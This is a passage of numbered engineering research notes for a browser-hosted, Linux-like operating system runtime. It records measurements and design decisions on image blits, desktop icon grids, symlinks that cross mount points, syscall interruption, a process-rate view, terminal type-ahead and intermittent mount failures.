    pictures.** `Surface.blits` and `Surface.blitsUnbacked`: "the payload channel dropped the map"
    and "the program drew nothing" are the same screen. `bench/m23-files/probe.py` found a batch the
    kernel had ACCEPTED with four blit ops in it, `blits: 0, blitsUnbacked: 4`, and named the three
    lines in three files that had to agree (`src/kernel/calls.mjs` passing three arguments,
    `src/kernel/wins.mjs` declaring two, `src/wm/winhost.mjs` calling `replay` with one).
    **And a blit must go through `drawImage`, never `putImageData`.** `putImageData` ignores the
    clip, the transform, the alpha and the composite, so a translucent payload over a known ground
    is the one reading that tells a renderer that composites from one that overwrites.

318. **A process can decode an image, and only in an awaited turn. `createImageBitmap` survives the
    realm lockdown — it is not in `TARGETS` — but a present binding is not a usable one.** Measured
    by `bench/m23-blit/`, which runs a real program on a real kernel in the realm M6 ships — both
    halves confirmed live, 10 bindings stripped with 0 remaining and `eval` refused by the CSP, and
    `scripts/serve.py --no-csp` flips that second reading to `no: eval returned 2`.
    A fresh decode of `/usr/share/logo.png` was started in each of the three states a process can be
    in: **NOT while parked in a syscall** (406.81 ms park, nothing settled, and not after one
    microtask either), **NOT while spinning** (400 ms), and **settled when awaited** — 0.30 ms in
    Chrome 158.0.8127.88 at dpr 2 and 0.12–0.18 ms across runs in Firefox 156 at dpr 1 (the
    committed artifact holds 0.12; a 2026-11-27 re-run read 0.18), with a COLD decode needing **7**
    macrotask turns in Chrome and **5** in Firefox. The pixels come back BYTE-EXACT against this
    repo's own `/usr/share/logo.rgba`: maxDelta **0**, 256 of 256 opaque pixels identical, in both
    engines (`bench/m23-blit/results-headless.json`, `results-firefox.json`).
    **So constraint 219's shape holds for a promise, and it is a design constraint.** A decode MUST
    NOT be folded into a syscall reply; a thumbnail loop over a directory MUST be `await`s between
    syscalls and a synchronous one cannot exist. `src/libos/syscall.mjs` needs no change and MUST
    NOT get one. **A gap between "a promise settled" and "a thumbnail exists" is closed by reading
    the pixels back**: `createImageBitmap` resolving says only that the platform accepted the bytes.
    **And a rejection is the error path R26's fallback is reached through.** `createImageBitmap`
    rejects on a format the platform will not take and on corrupt bytes, recorded as
    `rejected: <message>` rather than as a fault.
    **One naming trap, paid for once.** `src/libos/process.mjs` owns the key `realm` on every result
    row and spreads the program's `data` FIRST, so a program field of that name is silently
    overwritten: the first run of this measurement reported `createImageBitmap` ABSENT in a realm
    that had just used it. A program reporting through a result row MUST avoid `realm`, `clock`,
    `abiFingerprint`, `isolated`, `exiting`, `envKeys`, `envKinds`, `pid`, `calls`, `replies`,
    `errors`, `sinkBytes`, `sinkSum`, `sinkWrites`.

319. **An op with no destination extent means the size is chosen at decode time, not at draw time —
    so a thumbnail is produced at `cell × dpr` device pixels and a ratio enters the payload, not the
    op.** `DL_BLIT` draws the payload's own `BMP_W`/`BMP_H`, so a caller wanting a 32×32 thumbnail
    must produce a 32×32 payload, and on a dpr-2 surface a 96 CSS px cell wants 192 device px — the
    ratio `WEV_CLIENT` handed the process. Measured in Firefox 156 across three ratios: a 16×16
    source produces a 16×16 / 24×24 / 32×32 payload at dpr 1 / 1.5 / 2 and the blit lands at
    `plate.{x,y} + round((plateSide − fit)/2)` in all three, with the two decode routes — a `.png`
    through the platform decoder and a `.rgba` through `decodeBitmap` — producing the SAME extent.
    The gate asserts that agreement and not each route alone (`bench/m23-blit/firefox-views.py`).
    **A check must therefore recompute the extent from the program's own function**, which is
    `FILES_METRICS.thumbFit`: a clause restating "where the payload is and what colour it should be"
    is right at dpr 1 and wrong by the ratio everywhere else, with every expectation green.
    **And the same rule is why `DL_BLIT` cannot replace an integer upscale.**
    `src/bin/img.mjs`'s whole picture is `drawnBox`'s upscale of a small bitmap, and at the
    496×448 client it works through (scale 28, extent 448×448) a payload is **802,824 bytes per
    repaint** against **8,224 bytes** of fill-rects for the same picture. The op that program wants
    is a blit WITH a destination extent, which is an ABI change and not a call site.
    **CORRECTED. The cost figure stands and the conclusion drawn from it does not.**
    `src/bin/img.mjs`
    now draws every picture through `DL_BLIT` and pays exactly the 802,824 bytes above — one
    `stripPlan` strip at that extent, 13 `dataobj_set` calls through `DOBJ_F_APPEND` and one
    one-op `win_draw`, against 256 fill-rects in a single batch. What the paragraph above got
    wrong is the comparison, not the arithmetic: 256 fill-rects is the cost of upscaling a **16×16**
    source, and the fill-rect route is one op PER SOURCE PIXEL. A 640×480 photograph is 307,200
    source pixels and `DL_MAX_OPS` is 2,043, so that route cannot draw it at any price — which is
    why the program carried a `MAX_DRAW_PX` cap and showed a type icon for everything above it.
    The blit's cost is flat in the SOURCE and linear in the window, which is the opposite curve.
    A blit with a destination extent would still be the cheaper op for an upscale, and is still an
    ABI change; it is no longer a prerequisite for this program.
    **The ceilings are derived, never written.** `MAX_INLINE` (65,404) less `BITMAP_HEADER` (8) is
    **16,349 pixels per `dataobj_set` call**, so **127×127** (64,524 B) is the largest SQUARE one
    call carries and above it `dataobj_set` is a short-count loop with `DOBJ_F_APPEND`;
    `DOBJ_MAX_BYTES` (1,048,576) gives `THUMB_MAX_SIDE` **511**, and `DOBJ_BUDGET_BYTES` (8,388,608)
    is ~8 one-megabyte thumbnails for the WHOLE system, which is why `THUMB_CAP` holds a reserve for
    the clipboard and a drag rather than spending the budget on a listing.

## What M25 measured

320. **The desktop is a directory, and two renderers of one directory disagree on four axes rather
    than looking alike.** `git show 21ccf39:bench/m25-grid/iconview.mjs`'s `IconView` and
    `src/bin/files.mjs`' `FLOW_GRID` views both lay a listing out on a grid, and the survey that
    priced merging them (`git show 21ccf39:bench/m25-grid/probe.mjs`, 17 of 18 clauses) found four
    differences, each invisible from either file alone:
    **Fill order.** The desktop fills DOWN a column — item 0 → `(0,0)`, item 1 → `(0,1)`, over a
    14 × 8 grid at 1280×760. All four `FLOW_GRID` views fill ACROSS a row — item 1 → `(1,0)`, 13
    lanes. **The desktop's order is `FLOW_COLUMNS`', which is the LIST's.** Pointing a desktop at
    `VIEW_MEDIUM` reverses the order every reader's icons sit in.
    **Pitch.** Desktop 86×88 at PAD 8; medium 98×86 at PAD 6. **No `VIEWS` row can express 88**:
    the desktop wants `cellH` 82 and `cellHOf` derives 64 / 80 / 96 from `icon 48 + lines × 16`. A
    declared `cellH` override or an `ICON_CELL_H` of 86 is the choice, and there is no third option.
    **What a point map owes.** `cellAtPoint` ROUNDS at a cell's midpoint and CLAMPS — it answered
    **19,947 of 19,947** sampled points and missed 0. `itemAtPoint` FLOORS and returns `-1` — it
    refused **4,061 of the same 19,947 (20.4%)**. **Two questions, not one function written twice**:
    a drop quantizer owes an answer for every pixel a release can land on, and a hit test must
    select nothing when a press lands on paper or in the gutter.
    **Overflow.** At 1280×760 the desktop fits **112 cells** and places item 128 at **x = 1384**
    inside a `.icon-view { overflow: hidden }` — off screen and unclickable. The same count in a
    folder gives `scrollMax` **176** over content 860. The desktop's policy is a live defect and the
    folder's is the fix.
    They AGREE on the degenerate cases, which is why reading either file alone suggests one grid:
    a box too narrow for one cell clamps to a single lane in both, a zero box survives in both, an
    empty list is empty in both, and each declared inverse round-trips against its own partner.

321. **Tidying an icon and moving a file are two gestures that share one event, and the arbitration
    is one line.** A release inside a window's own listing is an ARRANGEMENT; a release on a
    DIRECTORY row is a MOVE into it. `src/bin/files.mjs` decides with
    `const into = i >= 0 && rows[i].dir ? rows[i].path : dir` and then `if (dragged && into ===
    dir)`, which is Windows' own rule.
    **Both branches must be asserted on the filesystem and never on the drawing**, because either
    reading alone is satisfied by a program that does one thing: a tidy that silently moved the file
    draws identically to a tidy. `--negative tidy-moves-file` turns **10 of 33** — wider than its
    name, and the breadth is the finding: 4 are the gesture and 5 are a CONSEQUENCE, because a moved
    row leaves the listing and `commitRows` prunes an arrangement whose name has no row (measured
    `arranged: []` beside `arrangements: 2`). **`and the program recorded it as landing nothing in
    its own directory` HOLDS under it** — the program still believes it landed nothing while the
    file has gone, which is why the filesystem is asked in a separate process.

322. **An arrangement must be keyed by name and hold a cell, and the two halves fail in different
    worlds.** Constraint 284 said an arrangement holds a CELL and never a pixel; M25 found the KEY
    is a second, independent requirement. **Held by INDEX**, a `mkdir bbb` that inserts a directory
    above an arranged item — directories sort first — moves an icon the reader never touched.
    **Held in PIXELS**, a resize re-flows the auto layout and the arranged item ends up between two
    cells and on top of a neighbour. `git show 21ccf39:bench/m25-grid/iconview.mjs`'s `placed` was
    keyed by publisher index. **And a pixel-held arrangement leaves the layout reading altogether,
    which is worse than being on the wrong square.** `--negative arrange-holds-pixel` is the
    program's own `--arrange-loose` flag and turns **7 of 33** — declared as four, and RESCOPED on
    the measurement: a loose entry is drawn at a point inside NO cell, so `cellOfItem` answers
    `null`, `indexBefore` is `-1`, and a names list of 11 stands against a grid holding 13. `two
    in-window drags arranged two items` and `and every item is drawn in the box the program reported
    for it` HOLD under it, which scopes the control to the UNIT.

323. **A folder's chrome costs a desktop a whole row of icons, so suppressing it is geometry and not
    decoration.** Measured at 1280×760: `viewBox` loses **50 CSS px at the top** (`CRUMB_H` 22 plus
    `HEAD_H` 28) and **26 at the bottom** (`FOOT_H` 20 plus the band), **76 of 760**, which takes
    the grid from **8 icon rows to 7**. A desktop has no address to show, no column header, no
    status footer and nothing to scroll, so the crumb at y = 39, the header at y = 14, the 132 px
    search field, the 26 px view button and the footer are all suppressible — but `VIEW_TOP` is
    `CRUMB_H + HEAD_H`, a module `const`, and
    `grep -rhoE '(FILES_METRICS|M)\.(rowMid|…|clientHeightFor)' www/ bench/ scripts/ src/bin/` finds
    **123 call sites across 21 files** reading geometry derived from it — 109 across 16 before M25's
    own page and probes were written, so it GROWS with every driver added and is a lower bound on
    the cost of changing those signatures. **The suppression must therefore be a process-global
    default and not a new argument**, on the precedent of `setViewControls`. Safe only while one
    `files` process holds one window.

324. **The home directory exists on any mounted read-write volume, before any process can ask, and
    creating it is not a reseed.** `std.sessionDir` falls back to `BASE_DIR` when `stat(HOME_DIR)`
    does not answer a directory, and `src/bin/sh.mjs` resolves its home ONCE at startup — so a
    volume where the home arrives later hands every shell the read-only base for the life of the
    page. `ensureHome` in `src/kernel/seed.mjs` creates it where the volume is prepared; constraint
    28 is untouched because nothing is installed into it. It is gated with the SEED and not
    separately (`cfg.noSeed` skips both), because `--negative no-seed` is the declared world with no
    session tree and an empty home there would make `sessionDir` answer `home: true` over a tree
    with nothing in it. **After the seed and never before it**: measured over the real
    `src/fs/vfs.mjs`, `rename` onto an EMPTY existing directory is ALLOWED and onto a NON-EMPTY one
    it is ENOTEMPTY, and the seed publishes its tree with one rename onto that name.

325. **-EINTR is a normal return and not a verdict, and a first syscall can be it.**
    `src/libos/syscall.mjs`'s entry check INTERRUPTS rather than observes: a pending signal bit
    answers -EINTR *without issuing the call*. Measured 2026-12-03 on the landing desktop, on a
    volume whose seed had just run, with `defaultHome` instrumented in `src/bin/sh.mjs`:
    `sessionDir`'s `stat(HOME_DIR)` — among the first syscalls a freshly spawned process makes —
    answered **-EINTR**, `sessionDir` read that as "there is no home", and the shell fell back to
    the read-only base: `pwd` → `/usr/share`, `echo $HOME` → `/usr/share`, while `files` had the
    session tree. The same call twenty lines later answered the directory. **No errno reached a
    reader and the whole suite was green.** `env.std.unInterrupted` is the one retry, and it is the
    one definition: the helper was written out identically in SEVEN programs over 14 call sites
    before `sessionDir` became its eighth caller.

326. **A process cannot emit SVG, so an icon a program draws is a PNG in the base, decoded and
    blitted.** The display list has `DL_FILL_RECT`, `DL_TEXT` and `DL_BLIT` and no path op, so
    `src/wm/icons.mjs`' vectors are unreachable from inside `files` — and once the desktop became a
    `files` process (D43) every icon silently became `glyph()`'s two rectangles, with `row.icon`
    resolved correctly by `makeRow` and read by nothing. The artwork is `/usr/icons/<leaf>.png`
    (`std.ICON_ART`), decoded through the thumbnail path and drawn with the op R26 already added.
    **It costs a second rendering of every one of those subjects**, since the shell goes on drawing
    them as SVG for the taskbar and the menus: it replaces a worse duplicate (`glyph()`) rather than
    adding one, and `scripts/mkicons.py` transcribes `icons.mjs`' own 48-unit coordinates.
    **The floor is derived and not chosen**: `ICON_ART_MIN` is 48 because `view.icon` is 16 in
    Details, Small icons and List, and a `files` window in the DEFAULT mode creating NO data object
    is load-bearing — `www/m10.html` reads the kernel's global `DataMgr.bytes` as its proxy for a
    released drop payload.

327. **A directory's `mtime` moves when an entry is added or removed, and its `size` is its entry
    count, so one `lstat` answers "did anyone else touch this".** Measured over the real
    `src/fs/vfs.mjs` under plain node: `applyOp`'s `stamp(dir)` is called by MKDIR, CREATE, SYMLINK,
    LINK, RMDIR, UNLINK and both sides of RENAME, and `VFS.#info` reports `inode.entries.size` for a
    directory. There is **no watch syscall in this ABI**, so a window that must notice a change
    polls — one `lstat` per `POLL_MS` against a `readdir` plus a rebuild. **Both fields**, because
    `VFS.now()` is `Date.now()` and a create plus an unlink inside one millisecond leave the mtime
    where it was. **What neither field catches** is a rename WITHIN one directory in the same
    millisecond as nothing else; F5 remains. A poll that re-listed unconditionally is a display list
    rebuilt five times a second, so `dirChanges` against `dirPolls` tells the two apart.

328. **A shortcut to a location is a symlink and wears its target's picture; a shortcut that runs a
    program is a `.desktop` launcher.** freedesktop reserves the extension for an `Exec=` with
    arguments, and this repository already prefers a symlink for a stored path — `vfs.symlink` puts
    its target in ONE journal record under that record's CRC-32, where an OPFS blob carries no
    integrity field at all (constraint 309). A symlink has no `Name` and no `Icon` field, so its
    LABEL is its filename and its PICTURE comes from where it POINTS: `iconOf` in
    `src/bin/files.mjs` asks `std.iconForPath(row.link, { isDir: row.linkDir })`, which costs one
    `readlink` and one following `stat` per link row and for no other row. The TYPE cell says
    **`LINK`** rather than the target's kind, because a reader deleting one needs to know it is a
    link — `unlink` takes the link and `rmdir` would take the directory — and `row.dir` is
    deliberately NOT set for a symlink for exactly that reason. `/` is the one directory that is not
    a folder (`ICON_BY_DIR`, one row): freedesktop's own name for that icon is `computer`.

329. **A symlink whose target crosses a mount point resolves. It did not, and this entry is the
    correction.** Measured 2026-12-04 at a real prompt on the landing desktop, after the desktop
    drew a generic page where a folder belonged — **the defect as it was found, kept verbatim**:

        $ ls -l ~/Desktop        lrwxrwxrwx 1 0 0 8 Programs
        $ ls ~/Desktop/Programs  ls: /home/nchafy/Desktop/Programs: ENOENT
        $ ls /usr/bin            cat clip ...
        $ cat /proc/mounts       provider /usr ro dev=5 ... opfs / rw dev=1

    `src/fs/vfs.mjs` resolved a symlink by splicing its target back into the path and continuing
    **inside its own tree**, and `/usr` is a different filesystem in the kernel's mount table — so
    the spliced `/usr/bin` was ENOENT on the journaled volume. A link to `/` or to anything under
    the session's tree stays on dev 1 and resolved.

    **This entry read "the consequence is a design constraint and not a bug to work around", and
    that was overruled.** Real Linux crosses mounts, a Linux-shaped runtime is this project's
    premise, and the price of the constraint was visible: a shortcut to `/usr/bin` could not be a
    symlink, against constraint 328's own rule. `docs/DECISIONS.md` §Corrections on the record is
    the precedent for a reversal kept rather than tidied away; `docs/research/` is append-only, so
    the correction lives here.

    **The fix is that an absolute target is not the holding filesystem's to resolve.** A symlink
    target is a path in the whole namespace, and `this.rootIno` is the whole namespace's root only
    for the mount at `/`. `VFS.#lookup` now throws `CrossMount` — the target with whatever
    components still followed the link spliced on — and `walkCrossings` in `src/fs/mounts.mjs`
    re-routes it through the mount table and runs the operation again wherever it lands.
    `src/kernel/calls.mjs` `atPath` is the one driver, and the read-only test moved INSIDE it, so
    the mount that may refuse a write is the one the link points at and not the one it lives on.

    **It cost `src/fs/` no capability, which was the risk.** `MountTable` was already pure and
    already in `src/fs/`, `walkCrossings` calls no filesystem object — `step` is the caller's — and
    `scripts/fsfuzz.py`'s purity lint still reports all 8 modules pure. The walk is therefore
    drivable under plain Node: `bench/fs-fuzz/hosttest.mjs` scores 22 cross-mount clauses against
    real VFS instances and a real mount table in milliseconds.

    **The bound is `MAX_LINKS` crossings, the same constant bounding the links followed inside one
    filesystem.** A cycle of absolute links is invisible to every individual filesystem — each hop
    is a legal one-hop crossing out of its own tree — so the walk is what refuses it: measured, a
    chain of 40 crossings resolves and 41 answers ELOOP. The exact POSIX reading, ONE budget of 40
    over the whole walk, was rejected on price: `hops` would have to be threaded through the options
    of every mutating VFS method, all twelve of `calls.mjs`' `decide` closures and `TmpFS`'s
    forwarding, about twenty-five edits whose only effect is on chains no reader can produce.

    **Two things still do not cross, and both are refusals rather than wrong answers.** `rename` and
    `link` hold two paths where a walk restarts with one, so a crossing met inside them falls out as
    `CrossMount`'s own code, **-EXDEV** — chosen over a restart that would have moved the mount
    under `from` while `to` kept the rel it was resolved for. And `realpath` on a path under `/tmp`
    is **-ENOSYS** as it always was: `LEXICAL_REALPATH` is `[proc, dev, provider]`, `TmpFS` carries
    no canonicalizer, and the refusal is taken before the filesystem is called. A relative target
    climbing out of a non-root mount with `..` still clamps at that mount's root; nothing here
    creates one, because `src/kernel/synth.mjs` throws EIO on a LINK node.

    **It was found by looking at the desktop** — the icon was wrong and every registered check was
    green (`docs/PRACTICES.md` P12). It is a check now: `scripts/check.py --only m3`'s `crossmount`
    section, 33 calls from inside a real process, with `--negative no-cross-mount` serving
    `src/fs/vfs.mjs` with the pre-fix branch back (6 red, 54 intact).

330. **A window holding `WROLE_DESKTOP` must not navigate. Activating a directory on it spawns a
    window.** A desktop has no Back button, no address strip and nothing to scroll — the chrome is
    suppressed by construction (constraint 323) — so a `relist` on it is a one-way trip: the
    wallpaper becomes a file listing a reader cannot leave. Measured 2026-12-04, after the Computer
    shortcut became a symlink to `/` (328) and a double-click reached the directory branch:
    `check_m14`'s own evidence came back with the desktop drawing
    `['bench', 'dev', 'home', 'proc', 'tmp', 'usr']` beside a window titled `files — /`. **It was
    latent before that and not introduced by it**: a plain FOLDER on the desktop reaches the same
    branch and was unreachable only because the default desktop ships none. The `.desktop` launchers
    the shortcuts replaced did the right thing by accident — `Exec=files /` SPAWNS — which is what
    `src/bin/files.mjs`'s `activate` now does for both a directory and a symlink to one when the
    process is the desktop.

331. **The separator in the address trail is a literal `/`, drawn as text.** It was two
    `DL_FILL_RECT`s whose strokes sat at `x + 1` and `x + 2` — upper-LEFT to lower-RIGHT, a
    **backslash** — under a comment that called it a chevron. A reader saw `/ \ usr \ bin` and
    asked that the filesystem always use `/`. No font was involved, so it was a drawing defect and
    not a rendering one. A text run rather than corrected strokes: `/` is the separator the paths
    themselves use, so the trail and the typed path field stop disagreeing. **Its width comes from
    `MONO_ADVANCE_PER_PX` and not from M19's table**: `advanceWidth` is indexed in SURFACE px and
    every number in that block is CSS px, so asking the table there is the ratio-shaped error that
    cost M11, M12 and M16. It sits in the `CRUMB_PAD` gap `crumbSegments` already leaves, so no
    segment's `x` or `w` moves, `crumbHit` — its declared inverse — is untouched, and a separator is
    NOT a row of `account.crumbs`, which is the list a press indexes.

## What the rates view measured

332. **A rate is computed in the viewer from two readings of a monotonic counter, and the kernel is
    never asked for one.** `top`'s %CPU is "the task's share of the elapsed CPU time **since the
    last
    screen update**" (<https://man7.org/linux/man-pages/man1/top.1.html>) and macOS `top` makes the
    same thing an explicit mode — `-d`, "count events relative to the previous sample" (top(1),
    macOS 26.7.2). Neither kernel publishes a rate, and this one must not either: it cannot know a
    reader's sampling cadence, `/proc` is regenerated per read and never cached, and constraint 72
    keeps the trace ring clock-free. **The divisor is the measured interval and never the nominal
    one.** `src/bin/top.mjs` refreshes when at least `REFRESH_MS` has passed, so the real
    interval slips whenever the tab is backgrounded, the process is parked or the kernel is busy —
    and dividing by the nominal figure OVER-reports by exactly the slip, which makes a saturated
    system the case it lies about worst. Measured: the same counter deltas over 4,000 ms read **125
    calls/s** against the nominal divisor's **500** (`bench/m26-rates/probe.mjs --control`, which
    moves that one clause and no other).

333. **The first sample has no predecessor and must not read zero, and a measured zero must not read
    as unknown.** Two claims about one process — "idle" and "not yet measured" — and a reader who
    cannot tell them apart kills the wrong one. The mark is `UNKNOWN_CELL`, `src/bin/files.mjs`'
    mark for a statted row with a zero stamp, which is the SECOND reader of a convention whose one
    definition belongs in `src/libos/std.mjs` (recorded in CLAUDE.md §Known second copies; the move
    is blocked on the fact that no program imports `src/libos/` statically — std arrives as
    `env.std` at run time and both copies are needed at module scope). **A backwards counter is an
    incomparable sample and not a negative rate**: one interval of the mark, then it recovers. It is
    *not* a pid-reuse guard — pids here are monotonic and never reused (`src/kernel/table.mjs:98`)
    and the counters are monotonic by construction, since `finish` adds a `read`'s return only when
    it is non-negative (`src/kernel/kernel.mjs:254`). The live route is `readTable`'s own
    absent-field-reads-zero rule, which would print a process's whole lifetime as a negative rate.

334. **A widened column head grows leftward into its neighbour, so renaming four heads moved four
    anchors.** `CALLS` → `CALLS/s` is two glyphs, and the figure columns are right-anchored.
    Measured at size 11 against `src/kernel/advance.mjs`'s own table: the pre-rates grid had **0.02
    CSS px** between `STAT`'s longest value (`spawning`, 53.0 px) and `CALLS`' head — touching — and
    the re-anchored grid has **4.66 px**, with `PROG`'s room unchanged at 188 px. **A tenth column
    does not fit**, which is why htop's `TIME+`/`CPU%` pair (htop(1) 3.5.3,
    <https://github.com/htop-dev/htop/blob/3.5.3/htop.1.in>) is not copied: a cumulative `KRNLms`
    needs 46.4 px plus a gap and every gap in the right block is already under 17, so it is paid for
    out of `PROG` — **137 px instead of 188, 20 characters of program name instead of 28**. The
    totals stay in `/proc/<pid>/status`. **And a percentage needs a glyph bound that is not a
    clamp**: `toFixed(1)` is unbounded in width and a 1,000,000.0 draws nine glyphs out of a column
    priced for six, over `READ/s` — so an off-scale figure reads `>999`, which says the figure left
    the scale where a clamp to `100.0` would assert saturation. This kernel services syscalls on one
    thread, so above 100% is a measurement fault and never a busy system.

335. **A desktop's arrangement grid is bounded by its viewport as well as by its listing, and the
    listing bound alone took fifteen of sixteen columns away.** `gridOf` in `src/bin/files.mjs`
    bounded an arranged grid's runs by `ceil(n / lanes)`, which is right for a FOLDER — everything
    past the listing is scrolled-to space — and is a CEILING rather than a floor for a window with
    no space past its own edges. A desktop's `run` is its COLUMN (`DESKTOP_VIEW` is `FLOW_COLUMNS`),
    so four icons gave `runs: 1` and `cellAtPoint` clamped every release into the icon column.
    Measured on the bare URL, Chrome headless, 2026-12-08: with the bound restored
    (`--control desktop-one-column`) a drag of `Programs` AIMED at `{lane: 9, run: 0}` of a
    `{lanes: 10, runs: 1}` grid was released at **x = 46** — the icon column — and `gridOf` with the
    fix answers `{lanes: 9, runs: 16}` where the same call answered `runs: 1`. **It was never about
    which of the two arrangement paths ran**: `Home`, which publishes no data object, was clamped
    into the same column by the same arithmetic as `Programs`, which publishes one — so the first
    reading of the report was FALSIFIED by the measurement meant to confirm it. Reported as "i
    can't really move files in the desktop in grid like manner", with `bench/m26-desktop/probe.py`
    **15 of 15 through it**, because its one arrangement clause aims at the FIRST free cell and that
    cell is inside run 0. `DESKTOP_VIEW.fills` is the difference as data and the bound is the larger
    of the two, so every cell is on screen OR reachable by the scroll and `lanes * runs >= n` still
    holds. No other view moved: `medium` at 470x570 / n=13 is still `{lanes: 4, runs: 4}`.

336. **A drag image appended to `document.body` cannot match a rule scoped to the desktop, so the
    chip a reader drags was unstyled text.** `src/wm/aero.mjs` carried `.aero-desktop .drag-image`
    while `install` puts that class on the desktop element and `WinHost`'s `#dragBegan` appends the
    chip to `document.body` — making the chip the desktop's SIBLING. Measured: dressed, `dragme.txt`
    draws a 76x22 box with `background rgba(16,38,62,.82)`, a 1 px light ring, `padding 3px 7px` and
    12 px Segoe UI; undressed, an 84x21 box with `rgba(0, 0, 0, 0)`, `box-shadow: none`, `0px`
    padding and the page's inherited 14 px monospace. **The undressed box is the larger of the
    two**, so a clause asserting the chip's SIZE passes on a coincidence and the reading must be a
    computed style. Scoping by the SHEET is what keeps the rule Aero's: it exists only on the pages
    that call `install`, and `www/m10.html` — the one page with a `.drag-image` rule of its own — is
    not one. Appending the chip inside the desktop is the other fix and is worse: `position: fixed`
    is viewport-relative only while no ancestor establishes a containing block. **Found by a control
    scoring its own declaration**: `--control no-kernel-name` declared that a nameless chip would
    still be a blank pill, and the run measured `{w: 0, h: 0}`.
    `bench/m26-dragname/probe.py --control undressed-chip` is the defect as a world, 4 of 5.

337. **A raw read is not one line, and returning at the first newline drops every line after it.**
    With `ICANON` off, `read` answers whatever has ARRIVED — not one committed line, which is the
    only thing the canonical discipline ever hands back. A reader typing ahead of a running command,
    or a driver sending keys with no gap between them, puts two or three lines in one buffer.
    Measured in `src/bin/sh.mjs`'s own line editor, Chrome headless, 2026-12-10: `echo a1\necho
    a2\necho a3\n` typed as one burst ran `echo a1`, ran `echo a2`, and **never ran `echo a3`** —
    with every character of a3 on screen. The unread tail must be STASHED and consumed before the
    next read, and a signal must clear it. `bench/m30-term/tab.py --control drop-type-ahead` is that
    world, moving `theTypeAheadLinesAllRan` alone.

338. **A terminal's own `ls /usr/bin` answers ENOENT about once in four runs, and it is the provider
    mount and not the shell.** `scripts/check.py --only m5` fails intermittently with
    `pipeline ok - {'why': '/usr/bin: ENOENT'}`. Measured 2026-12-10 across six runs: **ok, BROKEN,
    ok, FAIL, ok, ok, ok**. The address is `bench/m5-sh/program.mjs:144`,
    `env.std.listDir(env, "/usr/bin")` in the ORCHESTRATOR, and `runSh` is at `:152` — so **the
    listing fails before any shell process starts and `src/bin/sh.mjs` cannot be the cause, by
    construction**. `/usr` is mounted over the `local` provider by genuine ranged GETs
    (`src/kernel/providerfs.mjs`), and `mountProvider`'s capability probe refuses to mount at all
    when a server answers a range with the whole file. RECORDED and not fixed: the symptom is a
    mount that did not happen, the suite passed 34 of 34 in the same session, and a flake chased
    without a reproduction is a day spent the way the `pkill` one was.
    **It is not only `/usr`, and `--only m4` is the second address.** Measured 2026-12-11 over
    seven runs: **ok, ok, FAIL, ok, BROKEN, ok, ok** — the same shape and about the same rate, with
    `/bench` as the mount that did not happen. The reading is `yesPid: -44` (`-ENOENT` from
    `env.proc.spawn(SELF, ...)` at `bench/m4-fs/program.mjs:112`, `SELF` being
    `/bench/m4-fs/program.mjs`) and `head: -12` (`-ECHILD`, which only follows from it). So a FAIL
    here is NOT evidence about `yes`, the pipe or the SIGPIPE disposition: the writer never started.
    `BENCH_ENTRIES` is an explicit four-row list and not a glob, so adding a `bench/` directory
    cannot shift `entries[0]` and cannot be a cause. The same seven runs on the parent commit
    passed 4 of 4, which is too small a sample to separate the branches and is recorded so the next
    reader does not mistake it for one.

339. **A renamed system path leaves a tree behind, and the silence is a second defect — constraint
    28 facing the other way.** `/Users/Default` was `SEED_DEST` until M26. The seed runs once per
    volume and 28 forbids installing over a tree a reader has edited, so an existing volume is
    correctly NOT migrated — and the only way to learn that two trees existed was to read the
    filesystem. So a rename of a path the system creates MUST publish the old name's state at boot,
    and MUST say nothing when the old name is absent.
    **A migration must not be automatic and must refuse rather than overwrite.** Measured at a real
    prompt 2026-12-10: with `mine` in `~/note.txt`, `mv /Users/Default/note.txt ~/`
    left
    `cat ~/note.txt` reading `old-note` — `vfs.rename` has no `RENAME_NOREPLACE` and over a plain
    file refuses NOTHING (311), so the reader's current file is destroyed with no errno and nothing
    on screen. A move from `/Users` to `/home` does NOT answer -EXDEV (same mount, so 329 does not
    apply), which is what makes the hazard reachable at all.
    **WITHDRAWN 2026-12-14, by the owner's instruction, and the measurement above still stands.**
    The command was `oldhome` and the boot notice was `www/shell.mjs`'s `legacyNotice`; both are
    deleted, with the kernel's `legacyTree` read, `LEGACY_DEST`, `LEGACY_HOME_DIR` and the
    16-clause gate that proved them. A deleted file is cited by sha and never by a path that no
    longer resolves: `git show 0b08992:src/bin/oldhome.mjs` and
    `git show 0b08992:bench/legacy-home/probe.py`.
    So the publish-the-old-name requirement in this constraint's first paragraph is no longer met,
    and a reader whose volume carries `/Users/Default` is now told nothing. The hazard the second
    paragraph measured is unchanged: `vfs.rename` still clobbers, so the `mv` a reader reaches for
    unaided still destroys the file they have now. What was removed is the safe route, not the
    trap.

340. **The root is FHS-shaped, `/bin` is a symlink that really loads a program, and `/etc` is
    read-only.** The root was `bench dev home proc tmp usr` and is now
    `bench bin@ dev etc home proc tmp usr var`. `/bin -> /usr/bin` is the merged-`/usr` layout every
    current distribution ships, and **the symlink was measured before it was trusted**, because
    constraint 329 is this project's record of a cross-mount symlink resolving to nothing: at a real
    prompt, `ls -la /bin` answers 35 rows identical to `/usr/bin`'s with a mode beginning `l`,
    `/bin/ls /usr` lists the base, and `/bin/echo` RUNS — so resolution crosses the mount for
    `readdir` and for `SYS_spawn`'s program load alike (`atPath` → `walkCrossings`). The cost is
    329's own: `rename` and `link` answer -EXDEV through a crossing, so `mv /bin/x y` is refused
    where the narrower EROFS would be the better reason. **`/var` is empty and that is the clause**:
    nothing here writes system-wide variable data and `src/bin/dpkg.mjs` keeps its database
    per-session under `<home>/var/lib/dpkg`, mirroring `/var/lib/dpkg`. **`/etc` is a second
    provider mount and so is `MNT_RO`** — `mkdir /etc/x` answers EROFS — which is honest about a
    system with no writable system configuration; the route was chosen because `/etc/skel`'s two
    `.desktop` files are provider-served bytes, and a writable `/etc` would need them COPIED into
    the volume at boot, asking constraint 28's question a second time. `bench/m31-fhs/probe.py` is
    the gate: 30 clauses and 7 controls, `--control bin-as-a-directory` and `--control
    etc-unmounted` each moving exactly its declared set. `/opt` and `/usr/local` are still absent
    and are recorded in that probe's own spec table as measured absences rather than oversights.

341. **The deployed origin and `scripts/serve.py` must read one `_headers` file, and the branch that
    did it cannot be merged as it stands — measured, 24 of 34 checks.**
    `origin/worktree-preflight-isolation` (`33e35ec`, 2026-12-11) is the only branch in this
    repository that carries functionality `main` lacks: it reports that the deployed origin sent
    neither COOP nor COEP, so `SharedArrayBuffer` was undefined and the preflight failed four rows,
    and it makes `serve.py` read the same `_headers` the host reads. **It also fixes a live-looking
    check**: the preflight's Atomics row read PRESENT in that broken context, because `Atomics` is a
